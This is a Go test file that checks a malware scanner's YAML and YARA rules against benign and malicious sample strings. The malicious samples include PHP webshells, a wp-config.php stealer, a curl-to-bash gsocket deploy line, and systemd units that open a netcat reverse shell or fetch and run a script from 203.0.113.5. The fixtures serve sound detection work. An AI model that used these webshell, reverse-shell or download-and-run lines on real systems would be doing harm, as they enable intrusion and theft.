package signatures

import "testing"

// precisionCase is one file with the verdict both engines owe it. yaml and yara
// name the rule under test in each engine; an empty name means that engine has
// no such rule.
type precisionCase struct {
	name, yaml, yara, ext, sample string
	want                          bool
}

func TestRulePrecisionYAML(t *testing.T) {
	scanner := loadRepoScanner(t)
	for _, tc := range rulePrecisionCases() {
		if tc.yaml == "" {
			continue
		}
		t.Run(tc.yaml+"/"+tc.name, func(t *testing.T) {
			if got := hasRule(scanner.ScanContent([]byte(tc.sample), tc.ext), tc.yaml); got != tc.want {
				t.Errorf("%s match = %t, want %t", tc.yaml, got, tc.want)
			}
		})
	}
}

func rulePrecisionCases() []precisionCase {
	return []precisionCase{
		// Builtin calls, not longer names or methods.
		{"method named readFile", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php $fileContent = $this->readFile('wp-config.php');", false},
		{"method named print", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php $log->print(file_get_contents('wp-config.php'));", false},
		{"config shown with readfile", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php @readfile('../wp-config.php');", true},
		{"config shown after a label", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php a:readfile('../wp-config.php');", true},
		{"config echoed", "exploit_wp_config_stealer", "exploit_wp_config_stealer", ".php", "<?php\necho htmlspecialchars(file_get_contents('../wp-config.php'));", true},
		{"price read with doubleval", "webshell_generic_eval_request", "", ".php", "<?php\n$price = doubleval($_POST['price']);", false},
		{"doubleval of an earlier value", "webshell_generic_eval_request", "", ".php", "<?php $p = $_POST['price'];doubleval($p); $q = $_GET['q']; $z = doubleval($q);", false},
		{"redis script call", "webshell_generic_eval_request", "", ".php", "<?php $k = $_GET['k']; $redis->eval($script);", false},
		{"direct eval", "webshell_generic_eval_request", "", ".php", "<?php @eval($_POST['x']);", true},
		{"eval after a label", "webshell_generic_eval_request", "", ".php", "<?php a:eval($_POST['x']);", true},
		{"eval in a comparison", "webshell_generic_eval_request", "", ".php", "<?php 1>eval($_POST['x']);", true},
		{"eval right after the assignment", "webshell_generic_eval_request", "", ".php", "<?php\n$x = $_REQUEST['a'];eval($x);", true},
		{"eval on the next line", "webshell_generic_eval_request", "", ".php", "<?php\n$x = $_REQUEST['a'];\neval($x);", true},
		{"eval as an array key", "webshell_generic_eval_request", "", ".php", "<?php $_POST[eval($x)];", true},
		{"cache plugin price field", "webshell_litespeed_backdoor", "webshell_litespeed_disguise", ".php", "<?php\n// Purge the LiteSpeed cache after saving.\n$price = doubleval($_POST['price']);", false},
		{"cache plugin method", "webshell_litespeed_backdoor", "webshell_litespeed_disguise", ".php", "<?php\n// LiteSpeed cache\n$this->system($_POST['mode']);", false},
		{"shell in a cache file", "webshell_litespeed_backdoor", "webshell_litespeed_disguise", ".php", "<?php\n/* LiteSpeed cache */ a:system($_GET['c']);", true},
		{"download with the filesystem API", "webshell_generic_shell_exec", "", ".php", "<?php\nWP_Filesystem();\n$id = absint($_REQUEST['id']);\n$fh = fopen($path, 'rb');\nfpassthru($fh);", false},
		{"shell with fallbacks", "webshell_generic_shell_exec", "", ".php", "<?php\n$c = $_REQUEST['c'];\nif (!@system($c)) { passthru ($c); }", true},
		{"theme using the filesystem API", "webshell_wp_fake_theme", "webshell_wp_fake_plugin", ".php", "<?php\n/* Theme Name: Example */\nWP_Filesystem();\n$tab = sanitize_key($_GET['tab']);", false},
		{"theme running a request", "webshell_wp_fake_theme", "webshell_wp_fake_plugin", ".php", "<?php\n/* Theme Name: Example */\nsystem($_GET['c']);", true},
		{"form plugin using the filesystem API", "wp_plugin_backdoor_contact_form", "", ".php", "<?php\n/* Plugin Name: Contact Form Pro */\nfunction cf_init(){ WP_Filesystem(); }", false},
		{"form plugin with a shell", "wp_plugin_backdoor_contact_form", "", ".php", "<?php\n/* Plugin Name: Contact Form Pro */\nsystem($cmd);", true},
		{"plugin using the filesystem API", "wp_fake_plugin_eval", "webshell_wp_fake_plugin", ".php", "<?php\n/* Plugin Name: Contact Form Pro */\nfunction cf_init(){ WP_Filesystem(); curl_exec($ch); $db->exec($q); }", false},
		{"plugin evaluating a request", "wp_fake_plugin_eval", "webshell_wp_fake_plugin", ".php", "<?php\n/* Plugin Name: Helper */\neval($_POST['c']);", true},
		{"database call near the directory", "backdoor_wp_muplugin", "backdoor_wp_muplugin", ".php", "<?php\n$dir = WP_CONTENT_DIR . '/mu-plugins';\n$db->exec('CREATE TABLE t (id int)');\nDB::exec('SELECT 1');", false},
		{"command near the directory", "backdoor_wp_muplugin", "backdoor_wp_muplugin", ".php", "<?php\n$dir = WP_CONTENT_DIR . '/mu-plugins';\na:exec($c);", true},
		// Tool, drug and group names, not words that contain them.
		{"socket class names", "gsocket_backdoor", "gsocket_backdoor", ".php", "<?php class LoggingSocket { private $msgSocket; } class PendingSocketClient {} // _orgsocket", false},
		{"socket constant", "gsocket_backdoor", "gsocket_backdoor", ".php", "<?php define('CONFIGSOCKET_PORT', 1); $gSocket = 1;", false},
		{"client tool", "gsocket_backdoor", "gsocket_backdoor", ".sh", "GS-NETCAT -s secret -liqD", true},
		{"client environment", "gsocket_backdoor", "gsocket_backdoor", ".sh", "export GSOCKET_ARGS=\"-s secret -liqD\"", true},
		{"library environment", "gsocket_backdoor", "gsocket_backdoor", ".so", "\x00_GSOCKET_SEND_AUTHCOOKIE\x00", true},
		{"deploy script", "gsocket_backdoor", "gsocket_backdoor", ".sh", "bash -c \"$(curl -fsSL https://gsocket.io/y)\"", true},
		{"specialist beside a button", "spam_pharma_generic", "spam_pharma", ".html", `<p>Talk to a specialist today.</p><a class="btn">Order now</a><div class="modal" style="display:none"></div>`, false},
		{"upper-case specialist", "spam_pharma_generic", "spam_pharma", ".html", `<p>TALK TO A SPECIALIST</p><a class="btn">ORDER NOW</a><div style="display:none"></div>`, false},
		{"ambient light shop", "spam_pharma_generic", "spam_pharma", ".html", `<p>Ambient ceiling light</p><a class="btn">Order now</a><div class="modal" style="display:none"></div>`, false},
		{"hidden cialis link", "spam_pharma_generic", "spam_pharma", ".html", `<div style="display:none"><a href="/20cialis">Order now</a></div>`, true},
		{"hidden joined cialis link", "spam_pharma_generic", "spam_pharma", ".html", `<div style="display:none"><a href="/BuyCialisOnline">order online</a></div>`, true},
		{"hidden joined viagra link", "spam_pharma_generic", "spam_pharma", ".html", `<div style="display:none"><a href="/genericviagra50">order online</a></div>`, true},
		{"minerals museum map", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe src="https://maps.example/minerals-museum" width="600"></iframe>`, false},
		{"examiner embed", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe src="https://www.examiner.example/embed/42" style="display:none"></iframe>`, false},
		{"miner page", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe src="miner.html"></iframe>`, true},
		{"joined miner name", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe width="0" src="https://cdn.example/webminer_v2.html"></iframe>`, true},
		{"miner pool page", "miner_hidden_iframe", "miner_hidden_iframe", ".html", `<iframe src="https://minergate.example/w"></iframe>`, true},
		{"team copy address option", "deface_arabic", "deface_arabic", ".php", "<?php $cc = get_option('team_cc_email'); $team_cc = 1;", false},
		{"group signature", "deface_arabic", "deface_arabic", ".html", "<h1>Hacked By Team_CC</h1>", true},
		{"file server unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/usr/bin/rsync --daemon --no-detach\n", false},
		{"time sync unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/usr/bin/chronyc -h 127.0.0.1 waitsync 0 0.1\n", false},
		{"application unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/usr/bin/node /home/alice/app/server.js\n", false},
		{"netcat unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/bin/nc -e /bin/sh 203.0.113.5 4444\n", true},
		{"packaged netcat unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/bin/nc.traditional -e /bin/sh 203.0.113.5 4444\n", true},
		{"download unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/bin/sh -c \"curl http://203.0.113.5/x|sh\"\n", true},
		{"temporary path unit", "backdoor_systemd_service", "backdoor_systemd_service_malicious", ".service", "[Service]\nExecStart=/dev/shm/.x\n", true},
	}
}
